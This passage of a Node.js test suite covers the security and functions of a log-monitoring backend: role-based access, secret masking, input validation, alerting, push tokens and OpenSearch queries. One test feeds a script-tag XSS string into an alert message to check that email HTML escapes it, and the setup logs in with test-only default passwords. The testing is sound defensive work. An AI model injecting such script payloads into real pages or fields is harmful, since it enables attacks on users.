// Chạy toàn bộ:  npm test            (từ thư mục BE)
// Hoặc:           node --test BE/tests/api_security.test.js   (từ gốc dự án)
// Không cần Redis hay OpenSearch — test dùng SQLite tạm và mock.
// ─────────────────────────────────────────────────────────────
import test, { before, after } from 'node:test';
import assert from 'node:assert/strict';
import os from 'node:os';
import path from 'node:path';
import fs from 'node:fs';
import http from 'node:http';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const testDbPath = path.join(os.tmpdir(), `logpulse_test_${Date.now()}_${process.pid}.sqlite`);
process.env.NODE_ENV = 'test';
process.env.SQLITE_DB_PATH = testDbPath;
process.env.JWT_SECRET = 'test_jwt_secret_key_for_ci';
process.env.ENABLE_DEMO_STREAMER = 'false';
// Chặn mọi kênh gửi thật: dotenv không ghi đè biến đã đặt, nên khóa trong BE/.env không được nạp khi test
for (const key of ['DISCORD_WEBHOOK_URL', 'SMTP_USERNAME', 'SMTP_PASSWORD', 'ADMIN_EMAIL', 'FIREBASE_PROJECT_ID', 'FIREBASE_CLIENT_EMAIL', 'FIREBASE_PRIVATE_KEY', 'FIREBASE_SERVICE_ACCOUNT_PATH', 'GROQ_API_KEY', 'GEMINI_API_KEY']) {
  process.env[key] = '';
}
process.env.DISCORD_ENABLED = 'false';
process.env.EMAIL_ALERT_ENABLED = 'false';

const { httpServer, io } = await import('../search-api/index.js');
const { app: collectorApp, validateLogPayload } = await import('../collector/index.js');
const { redisConnection, redisPub, redisSub, rawLogsQueue } = await import('../queue/config.js');
const { default: db, luuTinNhanNoiBo, layDanhSachTinNhanNoiBo, luuLogDuPhong, getPushTokens, upsertPushToken, removePushToken } = await import('../database/sqlite.js');
const { isExpoPushToken, sendExpoPush } = await import('../search-api/pushService.js');
const { vectorizeWithFrozenVocab } = await import('../anomaly-engine/template-mining/vectorizer.js');
const { stopCronJobs, buildDailyDigestEmailHtml, cronConfig, loadCronConfigFromSqlite } = await import('../search-api/cronService.js');
const { alertConfig, loadConfigFromSqlite, buildAlertEmailHtml, normalizeDeduplicationPattern, checkDeduplication, getEffectiveCooldownMs, markChannelAlertSent, resetAlertBackoff } = await import('../search-api/alertService.js');
const { getPipelineHealth, recordPipelineLog } = await import('../search-api/pipelineMetrics.js');
const { buildTemplatesFromLogs, getTimelineConfig, getLogStats } = await import('../search-api/opensearchQueries.js');
const { buildLiveIncidentAiContext, sanitizeAiPayloadText } = await import('../search-api/aiService.js');
const { sanitizeLogEntry, parseLog, normalizeEnvironment } = await import('../parser/normalizer.js');
const { checkLogLineSingle, detectRuleBased } = await import('../anomaly-engine/rule-based/detector.js');
const { computeHybridAnomalyScore } = await import('../anomaly-engine/index.js');
const { replayPendingFallbackLogs, bulkIndexLogs, opensearchClient } = await import('../storage/opensearch.js');
const { createBatchBuffer } = await import('../parser/batchBuffer.js');
const { parseHdfsLine, parseBglLine } = await import('../datasets/stream_real_hdfs.js');
const { createErrorRateTracker } = await import('../anomaly-engine/statistical/detector.js');
const { layLogDuPhongChuaDongBo, BACKUP_DIR } = await import('../database/sqlite.js');
const { correlateAnomalyToIncident, checkAndEscalateOverdueIncidents } = await import('../search-api/incidentService.js');

const execFileAsync = promisify(execFile);
let apiBaseUrl;
let collectorServer;
let collectorBaseUrl;
let adminToken;
let viewerToken;

async function reqJson(url, options = {}) {
  const res = await fetch(url, {
    ...options,
    headers: {
      'Content-Type': 'application/json',
      ...(options.headers || {})
    }
  });
  const body = await res.json().catch(() => ({}));
  return { status: res.status, body };
}

before(async () => {
  await new Promise((resolve) => {
    httpServer.listen(0, '127.0.0.1', () => {
      const addr = httpServer.address();
      apiBaseUrl = `http://127.0.0.1:${addr.port}/api/v1`;
      resolve();
    });
  });

  await new Promise((resolve) => {
    collectorServer = collectorApp.listen(0, '127.0.0.1', () => {
      const addr = collectorServer.address();
      collectorBaseUrl = `http://127.0.0.1:${addr.port}/api/v1`;
      resolve();
    });
  });

  const adminLogin = await reqJson(`${apiBaseUrl}/auth/login`, {
    method: 'POST',
    body: JSON.stringify({ username: 'admin', password: 'admin123' })
  });
  assert.equal(adminLogin.status, 200);
  adminToken = adminLogin.body.token;

  const viewerLogin = await reqJson(`${apiBaseUrl}/auth/login`, {
    method: 'POST',
    body: JSON.stringify({ username: 'viewer', password: 'viewer123' })
  });
  assert.equal(viewerLogin.status, 200);
  viewerToken = viewerLogin.body.token;
});

after(async () => {
  stopCronJobs();
  io.close();
  await new Promise((r) => httpServer.close(() => r()));
  await new Promise((r) => collectorServer.close(() => r()));
  await rawLogsQueue.close().catch(() => {});
  redisConnection.disconnect();
  redisPub.disconnect();
  redisSub.disconnect();
  db.close();
  for (const suffix of ['', '-wal', '-shm']) {
    try {
      if (fs.existsSync(testDbPath + suffix)) fs.unlinkSync(testDbPath + suffix);
    } catch {}
  }
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 1: PHÂN QUYỀN & BẢO MẬT API (RBAC, JWT, Rate Limiter)
// ═══════════════════════════════════════════════════════════════
test('RBAC: Chặn request ẩn danh (401) trên các endpoint quản trị & sự cố', async () => {
  const checks = [
    reqJson(`${apiBaseUrl}/config`),
    reqJson(`${apiBaseUrl}/config`, { method: 'POST', body: JSON.stringify({ retentionDays: 15 }) }),
    reqJson(`${apiBaseUrl}/alerts/maintenance`, { method: 'POST', body: JSON.stringify({ enabled: true, minutes: 15 }) }),
    reqJson(`${apiBaseUrl}/anomalies/test_id_1/status`, { method: 'PATCH', body: JSON.stringify({ status: 'ACKNOWLEDGED' }) }),
    reqJson(`${apiBaseUrl}/anomalies/test_id_1/notes`, { method: 'POST', body: JSON.stringify({ note: 'test' }) }),
    reqJson(`${apiBaseUrl}/storage/retention/cleanup`, { method: 'POST', body: JSON.stringify({ days: 30 }) }),
    reqJson(`${apiBaseUrl}/reports/digest/trigger`, { method: 'POST' }),
    reqJson(`${apiBaseUrl}/audit/logs`),
    reqJson(`${apiBaseUrl}/cron/history`),
    reqJson(`${apiBaseUrl}/chat/messages`, { method: 'POST', body: JSON.stringify({ content: 'hello' }) })
  ];

  const results = await Promise.all(checks);
  for (const res of results) {
    assert.equal(res.status, 401, `Kỳ vọng HTTP 401 khi không có token, nhận ${res.status}`);
  }
});

test('RBAC: Chặn Viewer (403) khi gọi endpoint Admin nhưng cho phép thêm Note sự cố', async () => {
  const viewerHeaders = { Authorization: `Bearer ${viewerToken}` };
  db.prepare("INSERT OR IGNORE INTO su_co (id, trang_thai, ngay_cap_nhat) VALUES ('test_inc_1', 'ACKNOWLEDGED', ?)").run(new Date().toISOString());

  const adminOnlyReqs = await Promise.all([
    reqJson(`${apiBaseUrl}/config`, { method: 'POST', headers: viewerHeaders, body: JSON.stringify({ retentionDays: 10 }) }),
    reqJson(`${apiBaseUrl}/alerts/maintenance`, { method: 'POST', headers: viewerHeaders, body: JSON.stringify({ enabled: true }) }),
    reqJson(`${apiBaseUrl}/anomalies/test_inc_1/status`, { method: 'PATCH', headers: viewerHeaders, body: JSON.stringify({ status: 'ACKNOWLEDGED' }) }),
    reqJson(`${apiBaseUrl}/storage/retention/cleanup`, { method: 'POST', headers: viewerHeaders, body: JSON.stringify({ days: 30 }) }),
    reqJson(`${apiBaseUrl}/audit/logs`, { headers: viewerHeaders }),
    reqJson(`${apiBaseUrl}/cron/history`, { headers: viewerHeaders })
  ]);

  for (const res of adminOnlyReqs) {
    assert.equal(res.status, 403, `Kỳ vọng HTTP 403 với Viewer, nhận ${res.status}`);
  }

  const noteRes = await reqJson(`${apiBaseUrl}/anomalies/test_inc_1/notes`, {
    method: 'POST',
    headers: viewerHeaders,
    body: JSON.stringify({ note: 'Viewer điều tra tự động', type: 'INVESTIGATION' })
  });
  assert.equal(noteRes.status, 200);
});

test('Security: GET /config ẩn mật khẩu smtpPass và che webhook đối với Viewer', async () => {
  await reqJson(`${apiBaseUrl}/config`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({ smtpPass: 'secret_pass_123', discordWebhookUrl: 'https://discord.com/api/webhooks/123/abc' })
  });

  const adminCfg = await reqJson(`${apiBaseUrl}/config`, {
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(adminCfg.status, 200);
  assert.equal(adminCfg.body.smtpPass, '********');

  const viewerCfg = await reqJson(`${apiBaseUrl}/config`, {
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(viewerCfg.status, 200);
  assert.equal(viewerCfg.body.smtpPass, '********');
  assert.equal(viewerCfg.body.discordWebhookUrl, '********');
});

test('Incident Validation: Không cho đóng RESOLVED khi thiếu root_cause hoặc action_taken', async () => {
  const resMissing = await reqJson(`${apiBaseUrl}/anomalies/test_inc_resolve/status`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({ status: 'RESOLVED' })
  });
  assert.equal(resMissing.status, 400);

  const resValid = await reqJson(`${apiBaseUrl}/anomalies/test_inc_resolve/status`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({
      status: 'RESOLVED',
      priority: 'P1',
      root_cause: 'Database Failure',
      action_taken: 'Restart Service'
    })
  });
  assert.equal(resValid.status, 200);
  assert.equal(resValid.body.incident.status, 'RESOLVED');
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 2: COLLECTOR — xác thực đầu vào, Redis offline, timestamp
// ═══════════════════════════════════════════════════════════════
test('Collector Validation: Từ chối 400 khi thiếu trường chuẩn timestamp/service/level/message', async () => {
  assert.ok(validateLogPayload({ message: 'missing fields' }));
  assert.equal(validateLogPayload({
    timestamp: new Date().toISOString(),
    service: 'auth-service',
    level: 'ERROR',
    message: 'Database timeout'
  }), null);

  const badSingle = await reqJson(`${collectorBaseUrl}/logs`, {
    method: 'POST',
    body: JSON.stringify({ message: 'no timestamp or service' })
  });
  assert.equal(badSingle.status, 400);

  const badBatch = await reqJson(`${collectorBaseUrl}/logs/batch`, {
    method: 'POST',
    body: JSON.stringify({ logs: [{ service: 'api', level: 'INVALID_LVL', message: 'hi', timestamp: '2026-01-01T00:00:00Z' }] })
  });
  assert.equal(badBatch.status, 400);
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 3: SQLITE — chat, dự phòng, khởi tạo đồng thời, backup
// ═══════════════════════════════════════════════════════════════
test('SQLite: Chat lấy N tin mới nhất và lưu được vào bảng dự phòng log_du_phong', () => {
  const insertedIds = [];
  for (let i = 0; i < 6; i++) {
    const saved = luuTinNhanNoiBo({
      id: `test_chat_${i}_${Date.now()}`,
      nguoiGui: 'viewer',
      vaiTro: 'viewer',
      tenHienThi: 'Viewer Test',
      noiDung: `Msg ${i}`
    });
    insertedIds.push(saved.id);
  }
  const latest3 = layDanhSachTinNhanNoiBo(3);
  assert.equal(latest3.length, 3);
  assert.equal(latest3[2].id, insertedIds[5]);

  const fbId = luuLogDuPhong({
    id: `fb_test_${Date.now()}`,
    timestamp: new Date().toISOString(),
    service: 'collector-test',
    level: 'WARN',
    message: 'Fallback record check'
  });
  assert.ok(fbId);
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 4: ANOMALY ENGINE — Drain, Z-Score, Hybrid, ML, Rule
// ═══════════════════════════════════════════════════════════════
test('Drain Frozen Vocab: Luôn giữ nguyên số chiều vector cố định', () => {
  const vocab = [
    { id: 1, template: 'User logged in from <*>' },
    { id: 2, template: 'Connection timeout to port <*>' }
  ];
  const { vector, unknownCount } = vectorizeWithFrozenVocab([
    'User logged in from 192.168.1.10',
    'Completely unseen panic message xyz'
  ], vocab);
  assert.equal(vector.length, 2);
  assert.equal(vector[0], 1);
  assert.equal(unknownCount, 1);
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 5: PIPELINE HEALTH — trạng thái Collector, Parser, OpenSearch
// ═══════════════════════════════════════════════════════════════
test('Pipeline Health: Trả về 0ms thay vì số giả lập cứng khi chưa có log xử lý', async () => {
  const res = await reqJson(`${apiBaseUrl}/pipeline/health`, {
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(res.status, 200);
  assert.equal(res.body.latency.avgLatencyMs, 0);
});

test('SQLite: nhiều dịch vụ khởi động cùng lúc trên CSDL mới không bị lỗi trùng tài khoản', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'logpulse_init_'));
  const script = "const { default: db } = await import('./database/sqlite.js'); console.log('users=' + db.prepare('SELECT COUNT(*) AS c FROM nguoi_dung').get().c);";
  try {
    const runs = await Promise.all(Array.from({ length: 4 }, () => execFileAsync(
      process.execPath,
      ['--input-type=module', '-e', script],
      { env: { ...process.env, SQLITE_DB_PATH: path.join(dir, 'moi.sqlite') } }
    )));
    for (const { stdout } of runs) assert.match(stdout, /users=2/);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('Pipeline Health: Phản ánh đúng Collector, Parser Worker và OpenSearch đang chạy hay ngừng', async (t) => {
  let collectorUp = true;
  let workers = 1;
  let openSearchUp = true;
  t.mock.method(globalThis, 'fetch', async (url) => {
    assert.equal(url, 'http://localhost:4000/health');
    if (!collectorUp) throw new Error('ECONNREFUSED');
    return { ok: true };
  });
  t.mock.method(opensearchClient, 'ping', async () => {
    if (!openSearchUp) throw new Error('Connection Error');
  });
  t.mock.method(rawLogsQueue, 'getJobCounts', async () => ({ waiting: 0, active: 0, completed: 0, failed: 0, delayed: 0 }));
  t.mock.method(rawLogsQueue, 'getWorkersCount', async () => workers);
  const originalStatus = redisConnection.status;
  redisConnection.status = 'ready';
  try {
    const healthy = await getPipelineHealth();
    assert.equal(healthy.status, 'HEALTHY');
    assert.deepEqual([healthy.collector.status, healthy.parser.status, healthy.opensearch.status], ['OK', 'OK', 'OK']);

    openSearchUp = false;
    assert.equal((await getPipelineHealth()).status, 'DEGRADED', 'OpenSearch ngừng thì trạng thái chung không được là ổn định');

    recordPipelineLog({});
    assert.equal((await getPipelineHealth()).sources.status, 'OK');
    t.mock.timers.enable({ apis: ['Date'], now: Date.now() + 61 * 1000 });
    assert.equal((await getPipelineHealth()).sources.status, 'IDLE', 'Quá 60 giây không có log thì nguồn log không còn hoạt động');
    t.mock.timers.reset();

    collectorUp = false;
    workers = 0;
    const stopped = await getPipelineHealth();
    assert.equal(stopped.status, 'DEGRADED');
    assert.match(stopped.message, /Collector, Parser Worker, OpenSearch/);
    assert.deepEqual([stopped.collector.status, stopped.parser.status, stopped.opensearch.status], ['DOWN', 'DOWN', 'DOWN']);

    workers = 1;
    redisConnection.status = 'end';
    assert.equal((await getPipelineHealth()).parser.status, 'DOWN', 'Redis mất kết nối thì Parser không thể xử lý log');
  } finally {
    redisConnection.status = originalStatus;
  }
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 6: CẢNH BÁO & BÁO CÁO — Alert, Discord, Email, SLA, Cron
// ═══════════════════════════════════════════════════════════════
test('Alert Config: Kế thừa SMTP / Receiver Email từ env khi SQLite rỗng', () => {
  const prevUser = process.env.SMTP_USERNAME;
  const prevPass = process.env.SMTP_PASSWORD;
  const prevAdmin = process.env.ADMIN_EMAIL;
  try {
    db.prepare("UPDATE cau_hinh_he_thong SET gia_tri = '' WHERE khoa IN ('smtpUser', 'smtpPass', 'receiverEmail')").run();
    db.prepare("UPDATE cau_hinh_he_thong SET gia_tri = 'false' WHERE khoa = 'emailEnabled'").run();
    alertConfig.smtpUser = '';
    alertConfig.smtpPass = '';
    alertConfig.receiverEmail = '';
    alertConfig.emailEnabled = false;

    process.env.SMTP_USERNAME = 'bot@gmail.com';
    process.env.SMTP_PASSWORD = 'app_password_16';
    process.env.ADMIN_EMAIL = 'admin@gmail.com';
    loadConfigFromSqlite();

    assert.equal(alertConfig.smtpUser, 'bot@gmail.com');
    assert.equal(alertConfig.smtpPass, 'app_password_16');
    assert.equal(alertConfig.receiverEmail, 'admin@gmail.com');
    assert.equal(alertConfig.emailEnabled, true);
  } finally {
    if (prevUser === undefined) delete process.env.SMTP_USERNAME; else process.env.SMTP_USERNAME = prevUser;
    if (prevPass === undefined) delete process.env.SMTP_PASSWORD; else process.env.SMTP_PASSWORD = prevPass;
    if (prevAdmin === undefined) delete process.env.ADMIN_EMAIL; else process.env.ADMIN_EMAIL = prevAdmin;
  }
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 7: QUẢN LÝ NGƯỜI DÙNG, SỰ CỐ, CHAT SRE, PUSH, THÔNG BÁO
// ═══════════════════════════════════════════════════════════════
test('User Management CRUD & RBAC, Incident Assignee, SRE 1-1 DM & Minimalist Email HTML', async () => {
  // 1. RBAC chặn ẩn danh (401) và Viewer (403) trên quản lý tài khoản & giao việc
  const unauthUsers = await reqJson(`${apiBaseUrl}/users`);
  assert.equal(unauthUsers.status, 401);
  const viewerUsers = await reqJson(`${apiBaseUrl}/users`, {
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(viewerUsers.status, 403);
  const viewerAssign = await reqJson(`${apiBaseUrl}/anomalies/inc_assign_1/assignee`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ assignee: 'viewer' })
  });
  assert.equal(viewerAssign.status, 403);

  // 2. Admin tạo tài khoản viewer2, đăng nhập bằng viewer2, sau đó cập nhật
  const created = await reqJson(`${apiBaseUrl}/users`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({
      username: 'viewer2',
      displayName: 'Giám Sát Viên 2',
      password: 'password2',
      role: 'viewer'
    })
  });
  assert.equal(created.status, 201);
  assert.equal(created.body.user.username, 'viewer2');

  const v2Login = await reqJson(`${apiBaseUrl}/auth/login`, {
    method: 'POST',
    body: JSON.stringify({ username: 'viewer2', password: 'password2' })
  });
  assert.equal(v2Login.status, 200);
  const viewer2Token = v2Login.body.token;

  const updated = await reqJson(`${apiBaseUrl}/users/${created.body.user.id}`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({ displayName: 'Viewer 2 Updated', role: 'viewer' })
  });
  assert.equal(updated.status, 200);
  assert.equal(updated.body.user.displayName, 'Viewer 2 Updated');

  // 3. Giao việc sự cố cho viewer2
  const assignRes = await reqJson(`${apiBaseUrl}/anomalies/inc_assign_1/assignee`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({ assignee: 'viewer2' })
  });
  assert.equal(assignRes.status, 200);
  assert.equal(assignRes.body.incident.assignedTo, 'viewer2');

  // 4. Danh bạ Chat & Tin nhắn riêng tư 1-1 giữa viewer -> viewer2 không lộ sang kênh ALL
  const chatDir = await reqJson(`${apiBaseUrl}/chat/users`, {
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(chatDir.status, 200);
  assert.ok(chatDir.body.users.some(u => u.username === 'viewer2'));

  const unauthDmRead = await reqJson(`${apiBaseUrl}/chat/messages?peer=viewer2`);
  assert.equal(unauthDmRead.status, 401);

  const sendDm = await reqJson(`${apiBaseUrl}/chat/messages`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ content: 'Tin nhắn riêng tư viewer -> viewer2', recipient: 'viewer2' })
  });
  assert.equal(sendDm.status, 200);
  assert.equal(sendDm.body.nguoi_nhan, 'viewer2');

  const v2DmHistory = await reqJson(`${apiBaseUrl}/chat/messages?peer=viewer`, {
    headers: { Authorization: `Bearer ${viewer2Token}` }
  });
  assert.equal(v2DmHistory.status, 200);
  assert.ok(v2DmHistory.body.some(m => m.noi_dung === 'Tin nhắn riêng tư viewer -> viewer2'));

  const allChannel = await reqJson(`${apiBaseUrl}/chat/messages?peer=ALL`, {
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(allChannel.status, 200);
  assert.equal(allChannel.body.some(m => m.noi_dung === 'Tin nhắn riêng tư viewer -> viewer2'), false);

  // 5. Chặn Admin tự xóa mình & cho phép xóa viewer2
  const adminMe = db.prepare("SELECT id FROM nguoi_dung WHERE ten_dang_nhap = 'admin'").get();
  const selfDel = await reqJson(`${apiBaseUrl}/users/${adminMe.id}`, {
    method: 'DELETE',
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(selfDel.status, 400);

  const delV2 = await reqJson(`${apiBaseUrl}/users/${created.body.user.id}`, {
    method: 'DELETE',
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(delV2.status, 200);

  // 6. Email HTML tối giản chống XSS & bỏ thiết kế Indigo cũ
  const alertHtml = buildAlertEmailHtml({
    service: 'auth-service',
    level: 'FATAL',
    anomaly_score: 0.92,
    message: 'Out of memory <script>alert(1)</script>'
  });
  assert.ok(alertHtml.includes('&lt;script&gt;alert(1)&lt;/script&gt;'));
  assert.ok(alertHtml.includes('LogPulse Vận Hành'));
  assert.equal(alertHtml.includes('#6366f1'), false);

  const digestHtml = buildDailyDigestEmailHtml({
    from: new Date(Date.now() - 86400000).toISOString(),
    to: new Date().toISOString(),
    totalLogs: 1250,
    anomalyCount: 4,
    levels: { INFO: 1200, WARN: 40, ERROR: 8, FATAL: 2 },
    topServices: [{ service: 'payment-api', count: 500 }]
  });
  assert.ok(digestHtml.includes('TỔNG HỢP 24H'));
  assert.equal(digestHtml.includes('#6366f1'), false);
});

test('Push qua Expo: mã iPhone gửi tới máy chủ Expo, mã hết hạn bị xóa, mã FCM không đi đường này', async (t) => {
  const liveToken = `ExponentPushToken[live-${Date.now()}]`;
  const deadToken = `ExponentPushToken[dead-${Date.now()}]`;
  assert.equal(isExpoPushToken(liveToken), true);
  assert.equal(isExpoPushToken('fcm_android_token_abc'), false, 'Mã FCM của Android vẫn phải gửi qua FCM');

  for (const token of [liveToken, deadToken]) upsertPushToken({ token, username: 'viewer', platform: 'ios' });
  const calls = [];
  t.mock.method(globalThis, 'fetch', async (url, options) => {
    calls.push({ url, messages: JSON.parse(options.body) });
    return {
      ok: true,
      json: async () => ({
        data: [{ status: 'ok', id: 'ticket-1' }, { status: 'error', details: { error: 'DeviceNotRegistered' } }]
      })
    };
  });

  const sent = await sendExpoPush(
    [{ token: liveToken }, { token: deadToken }],
    { title: 'Tin nhắn riêng từ admin', body: 'Xin chào', data: { type: 'sre_chat', peer: 'admin' } }
  );

  assert.equal(sent, 1);
  assert.equal(calls.length, 1);
  assert.equal(calls[0].url, 'https://exp.host/--/api/v2/push/send');
  assert.deepEqual(calls[0].messages[0], {
    to: liveToken,
    title: 'Tin nhắn riêng từ admin',
    body: 'Xin chào',
    data: { type: 'sre_chat', peer: 'admin' },
    sound: 'default',
    priority: 'high',
    channelId: 'sre-alerts'
  });
  const remaining = getPushTokens({ targetUsername: 'viewer' }).map(e => e.token);
  assert.equal(remaining.includes(liveToken), true);
  assert.equal(remaining.includes(deadToken), false, 'Expo báo DeviceNotRegistered thì phải xóa mã');
  removePushToken(liveToken);
});

test('API JSON 404 & Push Token: Chuyển quyền sở hữu token khi đổi tài khoản và gỡ khi logout', async () => {
  // 1. Route /api/* không tồn tại phải trả JSON 404 (không trả HTML <!DOCTYPE>)
  const notFound = await reqJson(`${apiBaseUrl}/route-does-not-exist`);
  assert.equal(notFound.status, 404);
  assert.ok(notFound.body.error && notFound.body.error.includes('không tồn tại'));

  // 2. Đăng ký token cho viewer -> đăng ký lại cùng token cho admin -> chỉ còn thuộc admin
  const deviceToken = `fcm_test_token_${Date.now()}`;
  const unauthPush = await reqJson(`${apiBaseUrl}/push/register`, {
    method: 'POST',
    body: JSON.stringify({ token: deviceToken })
  });
  assert.equal(unauthPush.status, 401);

  const regViewer = await reqJson(`${apiBaseUrl}/push/register`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ token: deviceToken, platform: 'android' })
  });
  assert.equal(regViewer.status, 200);
  assert.equal(getPushTokens({ targetUsername: 'viewer' }).some(t => t.token === deviceToken), true);

  const regAdmin = await reqJson(`${apiBaseUrl}/push/register`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({ token: deviceToken, platform: 'android' })
  });
  assert.equal(regAdmin.status, 200);
  assert.equal(getPushTokens({ targetUsername: 'viewer' }).some(t => t.token === deviceToken), false);
  assert.equal(getPushTokens({ targetUsername: 'admin' }).some(t => t.token === deviceToken), true);

  // 3. Unregister khi đăng xuất
  const unreg = await reqJson(`${apiBaseUrl}/push/unregister`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({ token: deviceToken })
  });
  assert.equal(unreg.status, 200);
  assert.equal(getPushTokens({ targetUsername: 'admin' }).some(t => t.token === deviceToken), false);
});

test('Avatar Persistence & ISO Audit Timestamps: Lưu avatarUrl và chuẩn hóa ngày giờ kiểm toán', async () => {
  // 1. Viewer tự cập nhật avatar URL -> GET /auth/me trả về đúng avatarUrl
  const sampleUrl = 'https://res.cloudinary.com/demo/image/upload/v1/logpulse/avatars/test.png';
  const patchAvatar = await reqJson(`${apiBaseUrl}/auth/avatar`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ avatarUrl: sampleUrl })
  });
  assert.equal(patchAvatar.status, 200);
  assert.equal(patchAvatar.body.avatarUrl, sampleUrl);
  assert.equal(patchAvatar.body.user?.avatarUrl, sampleUrl);

  const meRes = await reqJson(`${apiBaseUrl}/auth/me`, {
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(meRes.status, 200);
  assert.equal(meRes.body.user?.avatarUrl, sampleUrl);

  // Dọn lại avatar viewer về null
  const clearAvatar = await reqJson(`${apiBaseUrl}/auth/avatar`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ avatarUrl: null })
  });
  assert.equal(clearAvatar.status, 200);

  // 2. RBAC & Validate trên /upload/avatar
  const missingBody = await reqJson(`${apiBaseUrl}/upload/avatar`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({})
  });
  assert.equal(missingBody.status, 400);

  const forbiddenUpload = await reqJson(`${apiBaseUrl}/upload/avatar`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ imageBase64: 'data:image/png;base64,iVBORw0KGgo=', targetUserId: 1 })
  });
  assert.equal(forbiddenUpload.status, 403);

  // 3. Tạo user kèm avatarUrl -> list & sửa -> xóa
  const createdWithAvatar = await reqJson(`${apiBaseUrl}/users`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({
      username: 'avatar_tester',
      password: 'Password@123',
      displayName: 'Avatar Tester',
      role: 'viewer',
      avatarUrl: sampleUrl
    })
  });
  assert.equal(createdWithAvatar.status, 201);
  assert.equal(createdWithAvatar.body.user?.avatarUrl, sampleUrl);

  const delAvatarTester = await reqJson(`${apiBaseUrl}/users/${createdWithAvatar.body.user.id}`, {
    method: 'DELETE',
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(delAvatarTester.status, 200);

  // 4. Audit logs & Cron history có ngày giờ ISO hợp lệ
  const auditRes = await reqJson(`${apiBaseUrl}/audit/logs?limit=20`, {
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(auditRes.status, 200);
  assert.ok(Array.isArray(auditRes.body.logs) && auditRes.body.logs.length > 0);
  for (const row of auditRes.body.logs) {
    assert.ok(row.thoi_gian && !Number.isNaN(new Date(row.thoi_gian).getTime()), `Invalid audit timestamp: ${row.thoi_gian}`);
    assert.ok(String(row.thoi_gian).includes('T'), `Expected ISO format with 'T': ${row.thoi_gian}`);
  }
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 8: OPENSEARCH — fallback, biểu đồ mẫu, track_total_hits
// ═══════════════════════════════════════════════════════════════
test('OpenSearch track_total_hits, resolveExactTotal & Dynamic Timeline Intervals: Không giới hạn 10,000 và chống bó cục 24h/7d', async () => {
  const osSource = fs.readFileSync(path.resolve('search-api/opensearchQueries.js'), 'utf-8');
  const trackMatches = osSource.match(/track_total_hits:\s*true/g) || [];
  assert.ok(trackMatches.length >= 6, `Kỳ vọng ít nhất 6 truy vấn OpenSearch bật track_total_hits: true, nhận được ${trackMatches.length}`);
  assert.ok(osSource.includes('resolveExactTotal'), 'Phải có helper resolveExactTotal để xử lý khi hits.total.relation === gte (10,000)');
  assert.ok(osSource.includes('opensearchClient.count'), 'Phải có fallback opensearchClient.count khi vượt ngưỡng 10,000');
  const analyticsSlice = osSource.slice(osSource.indexOf('export async function getAnomalyAnalytics'));
  assert.ok(analyticsSlice.includes('buildTemplatesFromLogs(rawHits, 8)'), 'getAnomalyAnalytics phải fallback trích xuất mẫu Drain khi thiếu field drain_template.keyword');

  const now = Date.now();
  const cfg1h = getTimelineConfig(new Date(now - 3600 * 1000).toISOString(), new Date(now).toISOString());
  const cfg6h = getTimelineConfig(new Date(now - 6 * 3600 * 1000).toISOString(), new Date(now).toISOString());
  const cfg24h = getTimelineConfig(new Date(now - 24 * 3600 * 1000).toISOString(), new Date(now).toISOString());
  const cfg7d = getTimelineConfig(new Date(now - 7 * 24 * 3600 * 1000).toISOString(), new Date(now).toISOString());
  assert.equal(cfg1h.interval, '2m');
  assert.equal(cfg1h.includeDate, false);
  assert.equal(cfg6h.interval, '10m');
  assert.equal(cfg6h.includeDate, false);
  assert.equal(cfg24h.interval, '30m');
  assert.equal(cfg24h.includeDate, true);
  assert.equal(cfg7d.interval, '4h');
  assert.equal(cfg7d.includeDate, true);

  const extracted = buildTemplatesFromLogs([
    { level: 'ERROR', service_name: 'auth-service', message: 'Failed login from 192.168.1.10 after 3 tries' },
    { level: 'ERROR', service_name: 'auth-service', message: 'Failed login from 10.0.0.22 after 5 tries' },
